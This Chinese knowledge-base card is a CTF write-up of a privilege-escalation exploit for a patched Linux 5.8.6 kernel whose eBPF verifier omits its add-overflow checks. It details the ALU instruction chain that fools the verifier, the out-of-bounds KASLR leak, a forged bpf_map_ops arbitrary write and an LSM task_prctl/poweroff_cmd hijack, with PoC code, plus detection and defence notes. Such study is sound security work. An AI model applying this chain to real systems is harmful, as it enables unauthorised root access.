---
id: binary-pwn-kernel-ebpf-scalar-min-max-add-overflow-lsm-poweroff
title: eBPF verifier scalar_min_max_add 缺失溢出检查：构造 0 范围寄存器 OOB 读写，劫持 LSM task_prctl 走 poweroff_cmd 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: ebpf-scalar-min-max-add-overflow-lsm-poweroff-lpe
tags:
- ebpf
- linux-kernel
- pwn
- verifier
- scalar-min-max
- oob
- arbitrary-write
- lsm
- privilege-escalation
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:44:02+08:00'
  notes: 已对照原文与图01-03核对：diff 确认 scalar_min_max_add 删除了 signed_add_overflows 及 umin/umax 回绕检查；六条 ALU 指令使 verifier 认为 r8=0、runtime 输入 0x100000000 得 0x110，与原文序列一致；OOB 读 array_map_ops/wait_list 自指针算 KASLR、伪造 bpf_map_ops + map_push_elem→array_map_get_next_key 的 4 字节任意写、LSM task_prctl hook→poweroff_work_func→poweroff_cmd→call_usermodehelper 链均与原文 exp.c 一致；修正一处：[r7+0xc8] 读到的是 wait_list 自指针（空链表 next/prev 同值），非严格 next。与既有通用卡 binary-pwn-kernel-ebpf-verifier-inconsistent-register-arbitrary-rw 为 related（触发点与提权收尾不同，非同链重复），dup-scan 无 pair。题目为 Linux 5.8.6 定制补丁，非上游受影响区间，未设 affected_versions。未复现。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-ebpf-scalar-min-max-add-overflow-lsm-poweroff/
draft: false
kb_aliases:
- 缺失 signed_add_overflows 提权
- eBPF ADD 溢出 verifier 绕过
- 0 范围寄存器越界读写
- poweroff_cmd 提权
- LSM task_prctl hook 劫持
---

## 一句话结论

当 eBPF verifier 的 `scalar_min_max_add` 缺少有符号/无符号溢出检查时，可用 `r8+=1; r8>>=1; r8<<=1; r8+=r8; r8>>=32; r8*=0x110/2` 让 verifier 认为寄存器范围是常数 0，而输入 0x100000000 时实际得到 0x110；借此把 map value 指针越界指回 `bpf_array` 头，OOB 泄漏 KASLR 并伪造 `bpf_map_ops` 取得任意写，最后劫持 LSM `security_hook_list.task_prctl` 为 `poweroff_work_func`、改写 `poweroff_cmd`，调用 prctl 触发 `call_usermodehelper` 以 root 执行命令。

## 原理

- **verifier 的职责**：eBPF 程序先由 verifier 解释执行并跟踪每个寄存器的 `smin/smax/umin/umax` 与 `var_off`；ADD 运算后必须做溢出检查（`signed_add_overflows`、无符号回绕），发现溢出就把范围重置为 `S64_MIN/S64_MAX`/`U64_MAX`。补丁删掉这段检查后，`dst_reg->smin_val += smin_val` 等直接相加会回绕，verifier 得到一个错误的小范围。
- **构造 0 范围寄存器**：初始 r8 的 smin/smax 为 `0x8000000000000000`/`0x7fffffffffffffff`。序列：
  - `BPF_ALU64_IMM ADD 1`：verifier 侧 smin→`0x8000000000000001`，smax→`0x8000000000000000`；
  - `RSH 1`：两者→`0x4000000000000000`；
  - `LSH 1`：两者→`0x8000000000000000`；
  - `BPF_ALU64_REG ADD r8,r8`：两个 `0x8000000000000000` 相加回绕为 0，verifier 认为 smin==smax==0；
  - `RSH 32`、`MUL 0x110/2`：仍是 0。
  实际输入 `0x100000000` 时依次得到 `0x100000001 → 0x80000000 → 0x100000000 → 0x200000000 → 2 → 0x110`，与 verifier 认知不一致。
- **OOB 读**：`r7 = &exp_map_value - r8`，verifier 认为没有减任何东西；`BPF_LDX_MEM` 从 `[r7]` 读到 `bpf_array.map.ops`（`array_map_ops`），减去固定偏移得 kernel base；从 `[r7+0xc8]` 读到 `freeze_mutex.wait_list` 的自指针（空链表下 next/prev 同值），结合偏移得到 map element 地址。
- **任意写**：在 map value 中伪造 `struct bpf_map_ops`，把目标 map 的 `ops` 指针 OOB 写成该 value 地址；同时把目标 map 的 `map_type` 改为 `BPF_MAP_TYPE_STACK`、`max_entries` 改为 `-1`、`spin_lock_off` 改为 0。之后 `BPF_MAP_UPDATE_ELEM` 走 `map->ops->map_push_elem(map, value, flags)`，实际调用 `array_map_get_next_key(map, key=value, next_key=flags)`：`index = *(u32*)value`，`*next = index + 1`，即 `*(u32*)flags = *(u32*)value + 1`；把 value 预置为“目标值-1”、flags 传目标地址，即 4 字节任意写。
- **控制流劫持到 root 命令**：LSM 的 `security_hook_heads.task_prctl` 链表项 `hp->hook.task_prctl` 位于可写 `.data`；把它覆盖为 `poweroff_work_func`，再把 `poweroff_cmd` 覆盖为 `/bin/chmod 777 /flag`。调用 `prctl(0,0)` 时 `security_task_prctl` 遍历 hooks 调用被改的函数指针：`poweroff_work_func → __orderly_poweroff → run_cmd(poweroff_cmd) → call_usermodehelper`，以 root 执行命令。`prctl` 的 option 是 32 位，无法直接传入 64 位函数地址，但劫持 hook 表项不受此限制。
- **为什么成立**：漏洞核心是 verifier 与 runtime 对同一条 ALU 指令的语义不一致；后续 OOB、伪造 ops、LSM 劫持都建立在“拿到一个 verifier 认为为 0 实际非 0 的标量”之上。

## 触发条件

- 目标内核的 eBPF verifier 缺失 ADD 溢出检查（本文为基于 Linux 5.8.6 的定制/打补丁内核；真实内核需对应 CVE）；
- 允许加载 eBPF 程序（`unprivileged_bpf_disabled=0` 或具备 CAP_BPF/CAP_SYS_ADMIN），程序类型可为 `BPF_PROG_TYPE_SOCKET_FILTER` 并用 `SO_ATTACH_BPF` 触发；
- 可创建 `BPF_MAP_TYPE_ARRAY` 等 map；
- 已知目标内核的 `bpf_array` value 偏移（本例 0x110）、`array_map_ops`、`poweroff_cmd`、`security_hook_heads.task_prctl` 等符号偏移；
- KASLR 开启时可先通过 OOB 读 `array_map_ops` 泄露基址。

## 利用步骤

1. 比对内核源码/补丁，确认 `scalar_min_max_add` 缺失 `signed_add_overflows` 与无符号回绕检查。
2. 用上述六条 ALU 指令构造 verifier 认为 0、runtime 为 0x110 的寄存器。
3. `r7 = &map_value - r8` 后 `BPF_LDX_MEM` 越界读 `array_map_ops` 与 map 堆地址，计算 KASLR。
4. 在另一个 map value 中伪造 `bpf_map_ops`（`map_push_elem = array_map_get_next_key` 等），OOB 覆盖目标 map 的 ops，并设置 `map_type=STACK`、`max_entries=-1`、`spin_lock_off=0`。
5. 调 `BPF_MAP_UPDATE_ELEM` 触发假的 `map_push_elem`，以 `value=目标值-1`、`flags=目标地址` 实现任意 4 字节写。
6. 覆盖 `security_hook_heads.task_prctl` 的 hook 为 `poweroff_work_func`，覆盖 `poweroff_cmd` 为命令字符串，调用 `prctl(0,0)` 触发 root 命令执行。

## PoC

关键 BPF 指令序列：

```c
BPF_ALU64_IMM(BPF_ADD, 8, 1),        // r8 += 1
BPF_ALU64_IMM(BPF_RSH, 8, 1),        // r8 >>= 1
BPF_ALU64_IMM(BPF_LSH, 8, 1),        // r8 <<= 1
BPF_ALU64_REG(BPF_ADD, 8, 8),        // r8 += r8（溢出，verifier 认为 0）
BPF_ALU64_IMM(BPF_RSH, 8, 32),       // r8 >>= 32
BPF_ALU64_IMM(BPF_MUL, 8, 0x110/2),  // r8 *= 0x88
BPF_MAP_GET_ADDR(0, 7),              // r7 = &exp_map_value
BPF_ALU64_REG(BPF_SUB, 7, 8),        // r7 -= r8（实际 -0x110）
BPF_LDX_MEM(BPF_DW, 0, 7, 0),        // r0 = array_map_ops
BPF_LDX_MEM(BPF_DW, 0, 7, 0xc8),     // r0 = wait_list->next
```

任意写触发（用户态）：把 `ctrlmap[0]` 设为 `0x100000000`、`ctrlmap[1]` 设为 2 后调用 `bpf_update_elem(expmapfd, &key, expbuf, target_addr)`，内部 `map_push_elem` 执行 `*(u32*)target_addr = *(u32*)expbuf + 1`；因此写入值前先减 1：

```c
expbuf64[0] = (poweroff_work_func & 0xffffffff) - 1;
bpf_update_elem(expmapfd, &key, expbuf, hp_hook);
expbuf64[0] = (poweroff_work_func >> 32) - 1;
bpf_update_elem(expmapfd, &key, expbuf, hp_hook + 4);
```

覆盖 `poweroff_cmd` 为 `/bin/chmod 777 /flag` 后 `prctl(0, 0)` 触发。

## 变体与关联

- [[binary-pwn-kernel-ebpf-verifier-inconsistent-register-arbitrary-rw]]：同类通用卡（RSH/ARSH/ROL/ALU sanitation 等不一致点、bpf_map_ops 伪造、modprobe_path/cred 收尾）；本卡是其“ADD 溢出检查缺失”实例，并新增 LSM task_prctl + poweroff_cmd 提权收尾。
- [[binary-pwn-kernel-cve-2021-3490-ebpf-alu32-bitwise-bounds-lpe]]：另一类 verifier 边界跟踪漏洞，可对照寄存器范围构造思路。
- 思想来源：CVE-2020-8835 用 smin/smax 低 32 位与 tnum 不一致构造越界。
- 变体：同类缺失检查还可能在 SUB/MUL/SHL 等路径；收尾可换 modprobe_path、core_pattern 或直接改 cred。
- 边界：verifier 溢出检查完整、`unprivileged_bpf_disabled=1`、LSM hooks 被只读保护（`__ro_after_init`）、内核启用 CFI 时链断。

## 检测与防御

- 检测：非特权用户加载含异常 ALU 链（连续 ADD/RSH/LSH/ADD r8,r8/RSH 32/MUL）的 eBPF 程序；内核崩溃栈落在 `security_task_prctl` 或 map op 回调；`poweroff_cmd` 内容异常变更。
- 防御：完整保留 verifier 的溢出与边界检查；生产环境设置 `unprivileged_bpf_disabled=1`；启用 BPF JIT hardening；及时更新内核；将 LSM hook 表放入只读段；监控 prctl 与 call_usermodehelper 异常调用。
